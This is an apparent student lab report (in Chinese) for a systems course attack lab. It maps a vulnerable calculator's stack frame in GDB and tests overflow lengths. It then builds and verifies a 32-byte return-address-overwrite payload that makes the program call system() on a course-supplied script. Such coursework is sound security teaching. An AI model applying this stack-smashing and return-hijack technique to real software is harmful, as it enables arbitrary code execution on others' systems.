# Lab 3: AttackLab 实验报告

> **课程**：计算机系统基础（ICS）  
> **实验环境**：Ubuntu (WSL2) x86-64 Linux · GDB + GEF（Intel 汇编语法）  
> **实验对象**：`attack/dark-calc`、`attack/dark-calc-nx`、`attack/dark-log`（均为 ELF64 x86-64，小端序，非 PIE）、辅助脚本 `attack/malware` 及随机化示例 `src/aslr.c`

## 摘要

本实验以三个循序渐进的 Linux x86-64 目标程序（`dark-calc`、`dark-calc-nx`、`dark-log`）为载体，围绕 **x86-64 栈帧布局、System V ABI 调用约定与现代二进制安全防护机制** 展开系统的逆向观察、对照实验与防御分析。实验首先通过静态反汇编与动态单步调试精确测绘 `input()` 栈帧坐标，并以五组临界长度输入验证栈缓冲区溢出如何引发 `SIGBUS`（单字节 `\0` 覆写跳入 `eval+0x29`）与 `SIGSEGV`（非规范地址）；随后从控制流复用（`eval+0x80` 触发 `malware`）、`main` 机器码与 `vmmap` 权限解析出发，依次完成可写可执行固定栈上的 11 字节代码注入（`exit 0` 优雅退出）、NX 不可执行栈与栈 ASLR 条件下的错位解码 ROP 链构造（结合 `src/aslr.c` 实证随机化边界），以及 Stack Canary 保护下利用结构体可控偏移 `f.len` 实现非连续跳过写入。全文在四次不同场景下独立验证了 System V ABI 16 字节栈对齐约束，并最终从代码审计、数据布局与硬件级防护（PIE、Canary、CET）角度归纳纵深防御体系。

| 目标程序 | NX（不可执行栈） | Stack Canary | PIE | 栈空间特征 | 对应任务 |
| :--- | :---: | :---: | :---: | :--- | :--- |
| `attack/dark-calc` | ✘（`rwx` 固定栈） | ✘ | ✘ | `init_fixed_stack` 映射固定栈 `0x721000800fxx` | 任务一 ~ 任务五 |
| `attack/dark-calc-nx` | ✔（`rw-` 系统栈） | ✘ | ✘ | 真实进程 `[stack]`（受系统 ASLR 影响） | 任务六（+ `aslr.c`） |
| `attack/dark-log` | ✔（`rw-` 系统栈） | ✔ | ✘ | 真实进程 `[stack]` + 逐函数 `fs:0x28` Canary | 任务七 |

---

## 任务一：观察 `input` 函数的栈帧结构（20 pts）

### 1.1 实验目的与分析方法

本任务旨在通过对 `attack/dark-calc` 的静态反汇编与动态单步调试，完整剖析 x86-64 System V ABI 下函数调用（`main` 调用 `input`）的生命周期，精确测绘 `input` 栈帧的内存布局（包括局部数组 `expression`、保存的帧指针 `Saved RBP` 与返回地址 `Return Address`），并在字节粒度上验证小端序存储规则与 `leave`/`ret` 栈帧销毁机制。

参考源码 `src/dark-calc.c` 中 `main` 与 `input` 的核心逻辑如下：

```c
#define MAXLEN 15
char command_buf[MAXLEN+16];

void input() {
  char expression[MAXLEN+1];
  printf("Enter an expression (length up to %d):\n", MAXLEN);
  if(!gets(expression) || strlen(expression) == 0) {
      puts(answer);
      exit(0);
  }
  strcpy(command_buf, expression);
}

int main(void) {
  while(1){
    input();
    eval();
  }
  return 0;
}
```

---

### 1.2 静态反汇编分析（`main` 与 `input`）

在 GDB 中对 `main` 与 `input` 执行反汇编（`disassemble main`、`disassemble input`），结果如下图所示：

![反汇编 main 与 input](images/disassemble%20main%20input.png)

由反汇编指令可以预先推导出以下关键事实（Intel 语法，目标操作数在左，源操作数在右）：

1. **调用点与理论返回地址**：
   - 在 `main` 函数中，`0x401acc <main+9>` 执行 `call 0x401977 <input>`；
   - 紧随其后的下一条指令位于 **`0x401ad1 <main+14>`**（`mov eax, 0x0`），即 `input` 执行完毕后理应返回的指令地址。
2. **函数序言与局部变量偏移**：
   - `input` 入口位于 `0x401977`，前三条指令构成标准函数序言：
     - `0x401977`: `push rbp`（保存调用者 `main` 的帧基址）
     - `0x401978`: `mov rbp, rsp`（建立 `input` 自己的帧基址）
     - `0x40197b`: `sub rsp, 0x10`（向下分配 `0x10` = **16 字节**栈空间）
   - 在 `0x401993` 调用 `gets@plt` 之前，指令 `lea rax, [rbp-0x10]; mov rdi, rax` 将 `rbp - 0x10` 作为首参数传入 `gets`。由此可知，16 字节局部数组 `expression[16]` 恰好占据 `[rbp - 0x10, rbp - 0x01]`，**与 `Saved RBP` 之间没有任何填充字节（padding）**。
3. **全局目标缓冲区地址**：
   - 在 `0x4019ca` 处可见 `mov edi, 0x6030d0`，随后调用 `strcpy@plt`，说明全局数组 `command_buf` 位于固定地址 **`0x6030d0`**。
4. **编译优化观察**：
   - 源码中的空串判定 `strlen(expression) == 0`，在汇编 `0x4019a4`–`0x4019ab` 中被编译器直接优化为 `lea rax, [rbp-0x10]; movzx eax, BYTE PTR [rax]; test al, al`——仅检验首字节 `expression[0]` 是否为 `\0`，省去了一次库函数调用开销。

---

### 1.3 动态追踪：函数调用与栈帧建立（Function Prologue）

为了观察函数序言执行全过程，我们在 `input` 的首条指令处设置精确地址断点 `b *input`（避免 GDB 自动跳过序言），然后运行 `run` 并逐步单步（`ni`）。

#### （1）刚进入 `input`（`0x401977`，`call input` 已完成压栈）

![停在 input 入口 0x401977](images/binputrun.png)

- 此时 `$rip = 0x401977`（即将执行 `push rbp`），`$rsp = 0x0000721000800fe8`，`$rbp = 0x0000721000800ff0`（仍为 `main` 的栈底）。
- 观察 `stack` 面板第 1 行：`[0x0000721000800fe8]` 处存放的 8 字节值正是 **`0x0000000000401ad1`**（`<main+000e>`），直接验证了 `call input` 会自动将返回地址压入栈顶。
- **固定栈机制洞察**：常规 Linux x86-64 程序的用户态栈通常位于 `0x7fffffffxxxx` 附近，而此处 `$rsp` 位于 `0x0000721000800fxx`。进一步观察 `stack` 面板 `+0x0010` 处可见 `main` 的返回地址为 `0x401c1f <__wrap_main+0011> mov rsp, r12`，`$r12` 保存着原始系统栈地址 `0x7fffffffd7f0`，且后续反汇编中可见辅助函数 `<init_fixed_stack>`。这说明实验程序通过 `__wrap_main` 主动映射并切换到了固定虚拟地址的栈空间，以确保不同实验环境下栈帧地址的一致性与可复现性。

#### （2）执行 `push rbp` 后（停在 `0x401978`）

![执行 push rbp 后](images/binputrun_ni1.png)

- 执行 1 次 `ni` 后，`$rsp` 向低地址移动 8 字节：`0x721000800fe8` → **`0x721000800fe0`**。
- 栈顶 `[0x721000800fe0]` 存入了调用者 `main` 的旧帧指针 **`0x0000721000800ff0`**（即 `Saved RBP`）。

#### （3）执行完 `mov rbp, rsp` 与 `sub rsp, 0x10` 后（停在 `0x40197f`）

![函数序言执行完毕](images/binputrun_ni3.png)

- 再执行 2 次 `ni` 后，`$rbp` 更新为 **`0x721000800fe0`**，`$rsp` 再向低地址移动 16 字节变为 **`0x721000800fd0`**。
- 此时新栈帧建立完毕：`$rsp = 0x721000800fd0` 恰好是 16 的整数倍，满足 x86-64 System V ABI 在 `call` 外部库函数（如 `printf@plt`、`gets@plt`）前的 **16 字节栈对齐要求**。

下表总结了函数序言阶段关键寄存器的演化过程：

| 阶段 | 当前 `$rip` | 刚执行的指令 | `$rsp` | `$rbp` | 栈顶 `[$rsp]` 内容 |
| :--- | :---: | :--- | :---: | :---: | :--- |
| 进入 `input` | `0x401977` | `call input` | `0x721000800fe8` | `0x721000800ff0` | `0x0000000000401ad1`（返回地址） |
| 第 1 次 `ni` | `0x401978` | `push rbp` | `0x721000800fe0` | `0x721000800ff0` | `0x0000721000800ff0`（Saved RBP） |
| 第 3 次 `ni` | `0x40197f` | `mov rbp, rsp` + `sub rsp, 0x10` | `0x721000800fd0` | `0x721000800fe0` | `0x0000000000000000`（`expression` 空间） |

---

### 1.4 内存布局实测：写入局部数组与小端序验证

在 `gets@plt` 返回后的第一条指令 `0x40199f` 处设置断点（`b *0x40199f`），继续运行（`c`）并在提示后输入易于在十六进制内存中辨识的字符串 `"12345678"`（ASCII 码为 `0x31`–`0x38`）。

![输入 12345678 后停在 0x40199f](images/input12345678.png)

程序停在 `0x40199f` 后，分别执行 `x/32xb $rsp`（按单字节查看 32 字节）与 `x/6gx $rsp`（按 8 字节 64 位整数查看 6 个 qword）：

![栈内存逐字节与按 8 字节对比](images/x32xb-x6gx-stack.png)

逐区域核对内存结果如下：

1. **`expression[0..7]`（`0x721000800fd0`–`0x721000800fd7`）**：
   - 按字节读取为 `0x31 0x32 0x33 0x34 0x35 0x36 0x37 0x38`，严格按字符顺序从低地址向高地址存储；
   - 按 8 字节整数读取为 `0x3837363534333231`（高字节在高地址、低字节在低地址），直观验证了 **x86-64 小端序（Little-Endian）** 字节排布规则。
2. **`expression[8..15]`（`0x721000800fd8`–`0x721000800fdf`）**：
   - `0x721000800fd8` 处为 `0x00`，即 `gets()` 在读取完换行符后自动补写的 C 字符串终止符 `'\0'`，其余字节保持为 `0x00`。
3. **`Saved RBP`（`0x721000800fe0`–`0x721000800fe7`，位于 `[rbp+0x00]`）**：
   - 逐字节为 `0xf0 0x0f 0x80 0x00 0x10 0x72 0x00 0x00`，按小端序组合为 `0x0000721000800ff0`，正是 `main` 的栈底指针。
4. **`Return Address`（`0x721000800fe8`–`0x721000800fef`，位于 `[rbp+0x08]`）**：
   - 逐字节为 `0xd1 0x1a 0x40 0x00 0x00 0x00 0x00 0x00`，按小端序组合为 `0x0000000000401ad1`，正是 `<main+14>` 的地址。

---

### 1.5 `input` 完整栈帧内存布局图

综合静态反汇编与动态内存快照，绘制 `input()` 栈帧的精确内存地址布局图（**高地址在上，低地址在下**）：

```text
高地址
+--------------------------------------+  0x721000800ff8
|  main 的返回地址 (8B)                 |  0x0000000000401c1f (<__wrap_main+17>)
+--------------------------------------+  0x721000800ff0  <-- main 的 $rbp
|  main 的 Saved RBP (8B)              |  0x00007fffffffd8a0
+======================================+  0x721000800fe8  [rbp + 0x08] (距首址 +24B)
|  input 的 Return Address (8B)        |  0x0000000000401ad1 (<main+14>)
+--------------------------------------+  0x721000800fe0  [rbp + 0x00] (距首址 +16B) <-- input 的 $rbp
|  input 的 Saved RBP (8B)             |  0x0000721000800ff0 (main 的 $rbp)
+--------------------------------------+  0x721000800fd8  [rbp - 0x08] (距首址 +8B)
|  expression[8..15] (8B)              |  0x00 0x00 0x00 0x00 0x00 0x00 0x00 0x00 (含 '\0')
+--------------------------------------+  0x721000800fd0  [rbp - 0x10] (距首址 +0B)  <-- input 的 $rsp
|  expression[0..7] (8B)               |  "12345678" (小端序: 0x3837363534333231)
+--------------------------------------+
低地址（栈生长方向 ↓；字符串写入方向 ↑）
```

> **核心偏移结论**：由于字符串由低地址向高地址写入，而栈帧控制信息位于局部数组上方的高地址处，因此从 `expression[0]` 出发：
> - 偏移 **0 ~ 15 字节**：局部数组 `expression[16]`；
> - 偏移 **16 ~ 23 字节**：`Saved RBP`（8 字节）；
> - 偏移 **24 ~ 31 字节**：`Return Address`（8 字节）。

---

### 1.6 动态追踪：数据拷贝与栈帧销毁（Function Epilogue）

在 `0x4019d5`（`leave`）处下断点并继续执行，随后单步执行 `leave` 与 `ret`：

#### （1）执行 `leave` 后、即将执行 `ret`（`0x4019d6`）

![执行 leave 后的状态](images/leave-act.png)

- 观察寄存器面板：`$rax` 与 `$rdi` 均为 `0x00000000006030d0 -> "12345678"`，证明 `strcpy(command_buf, expression)` 已将输入字符串成功拷贝至全局缓冲区 `command_buf`。
- `leave` 指令等价于 `mov rsp, rbp; pop rbp`：它先释放 `expression` 的 16 字节空间，再弹出 `Saved RBP`。执行完毕后，`$rbp` 准确恢复为 `main` 的帧基址 `0x721000800ff0`，`$rsp` 升至 `0x721000800fe8`，重新指向返回地址 `0x401ad1`。

#### （2）执行 `ret` 后（回到 `main+14`，`0x401ad1`）

![执行 ret 后返回 main](images/ret-act.png)

- `ret` 指令等价于 `pop rip`：从栈顶弹出 `0x401ad1` 载入指令指针 `$rip`，同时 `$rsp` 加 8 恢复为 `0x721000800ff0`。
- 程序顺利回到 `main` 准备调用 `eval()`，至此 `input` 函数调用的建立、使用与销毁形成完整闭环。

---

## 任务二：用不同长度的字符串输入测试 `dark-calc`（5 pts）

### 2.1 实验设计：基于栈帧边界的临界值选取

由任务一已知 `expression` 仅分配了 16 字节，但 `input()` 调用的 `gets()` 函数**不检查目标缓冲区长度**，会持续从低地址向高地址写入所有输入字符，并在末尾额外追加 1 字节的 `'\0'`（`0x00`）。

为了科学验证栈帧边界，我们选用全由数字 `'1'`（ASCII `0x31`）组成的字符串（保证传给 `eval` 的算术表达式本身语法合法，排除语法错误干扰），针对以下 **5 个关键临界长度** 进行理论预测与实测对比：

| 测试组 | 输入长度（不含 `\n`） | 实际写入字节数（含 `\0`） | 理论覆盖的栈帧区域 |
| :---: | :---: | :---: | :--- |
| **A** | **15** 个 `1` | 16 B | 恰好填满 `expression[0..15]`（15 字符 + 1 字节 `\0`），**无越界** |
| **B** | **16** 个 `1` | 17 B | 第 17 字节 `\0` 越界覆写 **`Saved RBP` 最低 1 字节**（`0xff0` → `0xf00`） |
| **C** | **23** 个 `1` | 24 B | 覆写整个 **`Saved RBP`**（偏移 16..23），**尚未触及返回地址** |
| **D** | **24** 个 `1` | 25 B | 第 25 字节 `\0` 恰好覆写 **`Return Address` 最低 1 字节**（`0x401ad1` → **`0x401a00`**） |
| **E** | **32** 个 `1` | 33 B | 完整覆写 **`Return Address`** 为 `0x3131313131313131`（非规范地址） |

---

### 2.2 终端批量实测结果

在 `attack/` 目录下依次使用 Python 生成上述 5 组输入并管道喂给 `./dark-calc`：

```bash
python3 -c 'print("1"*15)' | ./dark-calc
python3 -c 'print("1"*16)' | ./dark-calc
python3 -c 'print("1"*23)' | ./dark-calc
python3 -c 'print("1"*24)' | ./dark-calc
python3 -c 'print("1"*32)' | ./dark-calc
```

终端运行结果如下图所示：

![五组临界长度字符串测试结果](images/long1s-test.png)

实测现象汇总如下表：

| 测试组 | 输入长度 | 终端输出与运行结果 | 是否异常终止 |
| :---: | :---: | :--- | :---: |
| **A** | 15 | `Executing: echo $((111111111111111))` → 输出 `111111111111111`，下轮遇 EOF 输出 `42_is_The_Ànswer` 正常退出 | 否 |
| **B** | 16 | 同上（表达式输出仍被截断为 15 个 `1`），正常退出 | 否 |
| **C** | 23 | 同上（表达式输出仍被截断为 15 个 `1`），正常退出 | 否 |
| **D** | 24 | 打印提示后直接崩溃，终端报告 **`Bus error`**（`SIGBUS`） | **是（`SIGBUS`）** |
| **E** | 32 | 打印提示后直接崩溃，终端报告 **`Segmentation fault`**（`SIGSEGV`） | **是（`SIGSEGV`）** |

---

### 2.3 深入原理解析与 GDB 现场验证

上述实验呈现出三个极具启发性的系统底层现象，我们结合源码与 GDB 现场逐一剖析：

#### （1）为何 16 与 23 个 `'1'` 已破坏 `Saved RBP`，程序却未报错？

1. **返回地址完好**：在长度不超过 23 时（含 `\0` 最多写入 24 字节），偏移 24..31 处的 `Return Address`（`0x401ad1`）丝毫未动，因此 `input()` 执行 `ret` 仍能准确跳回 `main+14`。
2. **`main` 与 `eval` 未依赖受损的 `$rbp`**：观察任务一中 `main` 的反汇编可知，`main` 为 `while(1)` 循环，内部仅调用 `input()` 与 `eval()`，自身**没有通过 `[rbp - offset]` 访问栈上局部变量**；而 `eval()` 在被正常 `call` 进入后会执行自己的 `push rbp; mov rbp, rsp` 建立新栈帧，不受外层损坏的 `$rbp` 影响。
3. **退出路径绕过了 `main` 的 `leave/ret`**：管道数据读完后，下一轮 `input()` 检测到 `gets()` 返回 `NULL`，直接调用 `exit(0)` 结束进程，从未尝试使用受损的 `main` 帧指针返回。
4. **`eval` 的长度截断机制**：虽然 `strcpy` 将 16/23 个 `'1'` 拷入了全局数组 `command_buf`（大小为 `MAXLEN + 16 = 31` 字节，未越界），但 `eval()` 中的 `len = strlen(command_buf) > MAXLEN ? MAXLEN : strlen(command_buf)` 将其截断至 `MAXLEN = 15`，因此最终执行的命令仍是 `echo $((111111111111111))`。

#### （2）为何 24 个 `'1'` 触发的是 `Bus error`（`SIGBUS`）？—— 单字节空字符劫持控制流

在 GDB 中运行 `./dark-calc` 并输入 24 个 `'1'`，捕获到崩溃现场如下：

![输入 24 个 1 触发 SIGBUS 的 GDB 现场](images/SIGBUS-24-1s.png)

现场证据链条极其清晰，完美印证了我们的理论预测：

1. **Off-by-one 空字节覆写**：24 个 `'1'` 恰好填满 `expression`（16B）与 `Saved RBP`（8B），`gets()` 在末尾补写的第 25 字节 **`0x00`** 越界覆盖了小端序 `Return Address`（`0x0000000000401ad1`）的最低字节 `0xd1`，将其篡改为 **`0x0000000000401a00`**。
2. **意外成功跳转至 `eval` 中部**：`0x401a00` 恰好落在代码段合法指令边界上，对应 **`<eval+0029>: mov DWORD PTR [rbp-0x4], eax`**！因此 `input()` 执行 `ret` 时**没有崩溃，而是成功将控制流劫持到了 `eval()` 函数体内部**（跳过 `main` 与 `eval` 的函数序言）。
3. **解引用受损 `$rbp` 触发 `SIGBUS`**：由于未执行 `eval` 的序言，此时 `$rbp` 仍保持着 `input` 执行 `leave` 时弹出的被覆写值 **`0x3131313131313131`**。紧接着执行 `mov DWORD PTR [rbp-0x4], eax` 试图向非规范地址 `0x313131313131312d` 写入内存，引发异常，内核向进程投递 **`SIGBUS`（Bus error）**。

#### （3）为何 32 个 `'1'` 直接在 `ret` 处触发 `Segmentation fault`（`SIGSEGV`）？

在 GDB 中运行 `./dark-calc` 并输入 32 个 `'1'`，捕获到崩溃现场如下：

![输入 32 个 1 触发 SIGSEGV 的 GDB 现场](images/SIGSEGV.png)

1. **返回地址被彻底覆写**：32 个 `'1'` 完整覆盖了 `expression`（16B）、`Saved RBP`（8B）和 `Return Address`（8B），使栈顶 `0x721000800fe8` 的内容变为 `"11111111"`（`0x3131313131313131`）；同时第 33 字节 `'\0'` 还顺带把紧邻其后的 `main` 的 `Saved RBP` 最低字节清零（`0x7fffffffd8a0` → `0x7fffffffd800`）。
2. **非规范地址触发硬件保护异常**：`leave` 先将 `$rbp` 弹出为 `0x3131313131313131`；随后执行 `0x4019d6 <input+95>: ret` 时，CPU 试图把栈顶的 `0x3131313131313131` 载入 `$rip`。x86-64 架构要求合法虚拟地址必须满足**规范地址（Canonical Address）**约束（第 48~63 位必须与第 47 位一致，用户态地址高 16 位须全为 `0x0000`）。`0x3131313131313131` 违反该约束，CPU 直接在 `ret` 指令处抛出异常，操作系统向进程发送 **`SIGSEGV`（Segmentation fault）** 终止程序。

---

### 2.4 小结与安全启示

通过任务一与任务二的系统性实验，我们不仅精确建立了 `input()` 的栈帧坐标体系，更通过 **24 个 `'1'` 与 32 个 `'1'` 的对比实验** 直观验证了一个关键安全结论：

> 当程序使用无边界检查的输入函数（如 `gets`）向栈上局部缓冲区写数据时，超长输入会沿高地址方向依次覆写 `Saved RBP` 与 `Return Address`；一旦 `Return Address` 被改写为某个合法代码地址（即便如 24 个 `'1'` 仅改写了最低 1 字节），`ret` 指令就会将 CPU 控制流直接引导至非预期位置。这正是栈缓冲区溢出漏洞的根本成因。

---

## 任务三：利用缓冲区漏洞执行 `./malware`（25 pts 测试 + 5 pts 报告）

### 3.1 先分析攻击目标：`malware` 要检查“父进程链”

在构造 payload 之前，必须先弄清楚“成功”的判定标准是什么。`file` 命令显示 `attack/malware` 并不是 ELF 可执行文件，而是一个 **726 字节的 POSIX shell 脚本**；其核心逻辑如下：

```sh
current_process=$$
while [ "$current_process" -ne 1 ]; do
    parent_process=$(ps -o ppid= -p $current_process)
    process_name=$(ps -o comm= -p $parent_process)
    if [ "$process_name" = "dark-calc" ]; then
        found_dark_calc=true
        break
    fi
    current_process=$parent_process
done
...
if [ "$found_dark_calc" = true ]; then
    echo "### You have successfully detonated the bomb! Congratulations! ###"
```

它从**自身进程**出发，用 `ps -o ppid=` 逐级向上遍历祖先进程，只有当祖先链中出现名为 `dark-calc` 的进程时才打印 Congratulations。若在普通 shell 中直接运行 `./malware`，得到的是相反的结果：

![直接运行 malware（未被 dark-calc 触发）](images/task3-malware-direct.png)

**这一步对攻击方案具有决定性影响**：目标不是“让 CPU 跳到 malware 的代码去执行”（它是脚本，dark-calc 的地址空间里根本没有它的机器码），而是 **让 dark-calc 自己调用 `system()` 一类的函数去 fork/exec 出 malware**，使 `dark-calc → sh -c → malware` 的父子关系成立。换句话说，要“借用”程序里已经存在的执行能力，而不是凭空造一个。

---

### 3.2 可复用的能力：`eval()` 中的 `system()` 调用序列

`eval()` 的反汇编（Intel 语法）显示，它在最后两条调用上分别装载了 `printf` 与 `system` 的实参：

![反汇编 eval](images/disassemble%20eval.png)

其中与本任务直接相关的是末尾这段（前面是长度计算与包装字符串的搬运）：

```text
401a4d: 0f b6 15 77 02 00 00   movzx  edx,BYTE PTR [rip+0x277]     # 401ccb <wrapper_back+2>
401a54: 88 50 02               mov    BYTE PTR [rax+0x2],dl       ; 补上 "))"
401a57: be d0 30 60 00         mov    esi,0x6030d0                ; printf 第 2 实参 = command_buf
401a5c: bf 10 1d 40 00         mov    edi,0x401d10                ; "Executing: %s\n"
401a61: b8 00 00 00 00         mov    eax,0x0
401a66: e8 85 fd ff ff         call   4017f0 <printf@plt>
401a6b: bf d0 30 60 00         mov    edi,0x6030d0                ; system 第 1 实参 = command_buf
401a70: e8 6b fd ff ff         call   4017e0 <system@plt>
```

结合任务一得到的事实，可以得到三个关键推论：

1. **`command_buf` 位于固定地址 `0x6030d0`**，正是 `input()` 中 `strcpy(command_buf, expression)` 的目标。
2. **`input()` 里的 `strcpy` 拷贝的是完整的输入字符串**；`MAXLEN = 15` 的截断只发生在 `eval()` 自己的 `len = strlen(...) > MAXLEN ? MAXLEN : ...` 与随后的 `memmove` 中。也就是说，**只要跳过 `eval()` 前半段的“拼包装”代码，`command_buf` 里就仍然是原封不动的输入内容**。
3. `0x401a6b`–`0x401a70` 这两条指令已经把 `rdi` 赋成 `command_buf` 并调用 `system()`。

于是攻击思路成形：**用栈溢出把 `input()` 的返回地址改成 `eval+0x80`（即 `0x401a57`），让 `input()` 返回后直接落进 `eval()` 已经准备好参数的调用现场**，从而执行 `system("./malware ...")`。

---

### 3.3 为什么选择 `eval+0x80`（`0x401a57`）：四种候选落点的对照实验

“劫持返回地址”只是手段，**落在哪一条指令上**才是本任务的核心。我们实测了四种候选，并用 `sh -c` 与 GDB 复现了失败原因：

| 返回地址 | 落点性质 | 到达时 `$rsp % 16` | ABI 要求 | 实测结果 |
| :--- | :--- | :---: | :---: | :--- |
| `0x4019d7`（`eval` 序言） | 函数入口 | 0 | 8 | SIGSEGV；且命令被重新包装为 `echo $((./malware #AAAA))` |
| `0x4017e0`（`system@plt`） | 函数入口 | 0 | 8 | SIGSEGV（崩溃在 glibc `do_system`，system.c:117） |
| `0x4019d6` → `0x4017e0` | 先过一条 `ret` gadget 再到函数入口 | 8 | 8 | 成功（但是 40 字节 payload） |
| **`0x401a57`（`eval+0x80`）** | **函数内部的 `call` 现场** | **0** | **0** | **成功（本方案，32 字节 payload）** |

#### （1）落点不能是 `eval` 入口：包装流程会毁掉命令

若只把返回地址改成 `eval` 的入口 `0x4019d7`，程序会照常执行 `len`、`memmove`、`memcpy` 与 `wrapper_back` 的写入，最终交给 shell 的字符串被截断成：

```text
Executing: echo $((./malware #AAAA))
```

`#` 在 `$(( ))` 的算术表达式内部**并不是注释符号**（注释语义只在外层 shell 词法分析时生效），因此 shell 把它当成非法的算术表达式。直接验证这一字符串的行为：

```bash
$ sh -c 'echo $((./malware #AAAA))'
sh: 1: arithmetic expression: expecting primary: "./malware #AAAA"
$ echo $?
2
```

`./malware` 从未被执行，炸弹自然不会响。**这正说明“覆写返回地址”必须精确落到“包装已完成、`system` 尚未调用”的那个时间窗口内。**

> 注：本次实测中该落点还叠加了栈对齐错误（到达 `eval` 入口时 `$rsp % 16 == 0`，而函数入口要求 8），进程最终在 `do_system` 内部崩溃；但即便修复了对齐，上面这条语义上的失败依然存在——两个原因相互独立，落点 `0x401a57` 同时避开了它们。

#### （2）落点不宜直接是 `system@plt`：栈对齐与 `$rdi` 都没有保证

x86-64 System V ABI 规定：**执行 `call` 指令前 `$rsp` 必须是 16 的整数倍**（于是被调用函数入口处 `$rsp % 16 == 8`）。`input()` 的 `leave; ret` 弹出返回地址后，`$rsp` 恢复到 `0x721000800ff0`，满足 `% 16 == 0`——这恰好是“`call` 之前”的对齐状态，却是“函数入口”的错误对齐状态。

GDB 实测：直接跳到 `system@plt` 时以 `$rsp = 0x721000800ff0`（`% 16 == 0`）进入 `__libc_system`，随即在 `do_system` 内部崩溃：

```text
>>> system 入口: rdi=0x6030d0  rsp=0x721000800ff0  rsp%16=0
Program received signal SIGSEGV, Segmentation fault.
#0  0x00007ffff7c5be95 in do_system (line=...) at ../sysdeps/posix/system.c:117
```

但除了栈对齐，直接跳 `system@plt` 还藏着第二个更隐蔽的风险：它依赖 `strcpy` 返回后 **caller-saved 的 `$rdi` 恰好仍然指向 `0x6030d0`**，而 System V ABI 并不保证这一点。回顾任务二 2.3(3) 中 32 个 `'1'` 的 `SIGSEGV` 崩溃现场截图，glibc 的 `__strcpy_evex` 就把 `$rdi` 留成了 **`0x6030c0`**（而 `command_buf` 位于 `0x6030d0`）——只要 `strcpy` 的实现细节发生变化，直接跳 `system@plt` 就会把错误的指针交给 `system()`。而落进 `0x401a57` 之后，`0x401a6b` 会执行 `mov edi, 0x6030d0` **显式重新装载参数**，彻底消除对库函数内部实现的依赖。

若在返回地址与 `system@plt` 之间垫一条 `ret` gadget，使 `$rsp` 再抬高 8 字节（`% 16 == 8`），同一个 payload 立刻成功——这从反面验证了上面的对齐分析（也与后续 ROP 任务中调用库函数时必须满足 16 字节栈对齐遵循同一原理）。

#### （3）`eval+0x80` 天然满足对齐

落点 `0x401a57` 是 `call printf` **之前**的指令，正常执行到此处时 `$rsp % 16 == 0`；而 `input()` 的 `ret` 恰好把 `$rsp` 留成 `0x721000800ff0`（`% 16 == 0`）。两者一致，因此**不需要任何额外的 `ret` gadget**，payload 只需 32 字节。

顺带说明：`0x401a6b`（`mov edi, 0x6030d0; call system@plt`）同样是合法落点——到达时 `$rsp % 16 == 0`，实测也能引爆；它只是跳过了 `printf`，输出里会少一行 `Executing:`。本文选择 `0x401a57`，是因为保留这行日志能让“命令最终变成了什么”在终端上直接可见，更便于验证与取证。

---

### 3.4 payload 的字节级构造

综合以上分析，`payload.py` 按“`expression`（16 字节）+ `Saved RBP`（8 字节）+ `Return Address`（8 字节）”三段拼接：

```python
RET_ADDR = 0x401A57            # eval+0x80: mov esi, 0x6030d0
CMD      = b"./malware #"      # '#' 之后的填充字节交给 shell 注释掉

payload  = CMD + b"A" * (16 - len(CMD))    # 刚好填满 expression[16]
payload += b"B" * 8                        # 覆盖 Saved RBP
payload += RET_ADDR.to_bytes(8, "little")  # 覆盖 Return Address
```

各字段逐字节含义如下（payload 共 32 字节，`xxd` 实测）：

```text
00000000: 2e2f 6d61 6c77 6172 6520 2341 4141 4141  ./malware #AAAAA
00000010: 4242 4242 4242 4242 571a 4000 0000 0000  BBBBBBBBW.@.....
```

| payload 偏移 | 对应栈地址（`rbp = 0x721000800fe0`） | 覆盖对象 | 内容 |
| :---: | :---: | :--- | :--- |
| `0x00`–`0x0a` | `0x...fd0`–`0x...fda` | `expression[0..10]` | 命令 `./malware #`（11 字节） |
| `0x0b`–`0x0f` | `0x...fdb`–`0x...fdf` | `expression[11..15]` | `A` × 5，纯填充（不得含 `0x0a`） |
| `0x10`–`0x17` | `0x...fe0`–`0x...fe7` | **Saved RBP** | `B` × 8 = `0x4242424242424242` |
| `0x18`–`0x1f` | `0x...fe8`–`0x...fef` | **Return Address** | `0x0000000000401a57`（小端 `57 1a 40 00 ...`） |

三个设计要点：

1. **为什么要有 `#`**：`strcpy` 是“遇到第一个 `0x00` 才停”的逐字节拷贝，所以 payload 中偏移 `0x10` 之后的内容（`B` 与返回地址的低 3 字节 `57 1a 40`）同样会被拷进 `command_buf`。若不加 `#`，shell 会把 `./malwareAAAAABBBBBBBBW\x1a@` 当成一个文件名去执行，必然失败。用“空格 + `#`”让 shell 从 `#` 起把整行视为注释，实际执行的命令就干净地退化为 `./malware`。
2. **`command_buf` 为何不会被截断成 15 字节**：截断只发生在 `eval()` 的 `len`/`memmove` 逻辑里；本方案跳过了这段代码，`command_buf` 保持着 `input()` 中 `strcpy` 拷入的原样（实测 27 字节：`"./malware #AAAAABBBBBBBBW\032@"`）。
3. **等价的变体**：也可以在偏移 `0x09`（第 10 个字节）处直接放一个 `0x00`（`gets` 会原样写入 NUL 字节），让 `strcpy` 在此截断，于是 `command_buf` 恰好是 `"./malware"`，不需要 `#`。该变体同样实测成功；本报告选择 `#` 方案，因为它与实验提示的 shell 注释语义相呼应，也不依赖“嵌入式 NUL”这一实现细节。

---

### 3.5 GDB 现场验证

#### （1）`input()` 执行 `leave` 之前：栈上三个槽位全部就位

在 `0x4019d5`（`leave`）下断点，用 `run < payload` 注入后观察：

![GDB 停在 leave：栈上的 expression / Saved RBP / Return Address](images/task3-gdb-leave.png)

```text
0x721000800fd0: 0x7261776c616d2f2e  0x4141414141232065
0x721000800fe0: 0x4242424242424242  0x0000000000401a57
0x6030d0 <command_buf>: "./malware #AAAAABBBBBBBBW\032@"
```

- `0x...fe0`（`Saved RBP`）已是 `0x4242424242424242`，`0x...fe8`（`Return Address`）已是 `0x401a57`——**任务一中测得的 +16 / +24 偏移在此被“武器化”**。
- `command_buf` 的内容与 payload 前 27 字节完全一致，说明“越界写入的字节同样会被 `strcpy` 拷进全局缓冲区”这一副作用也可被利用。
- 细节：GEF 的 `trace` 面板此时把 `input()` 的“调用者”显示成 `eval()`（`0x401a57`）而不是 `main`——因为它只认栈上的返回地址。这从调试器视角再次印证了控制流已被劫持。

#### （2）`input()` 的 `ret` 之后：落进 `eval+0x80`

![GDB 停在 eval+0x80（0x401a57）：$rsp 已回到 0x721000800ff0](images/task3-gdb-inner-original.png)

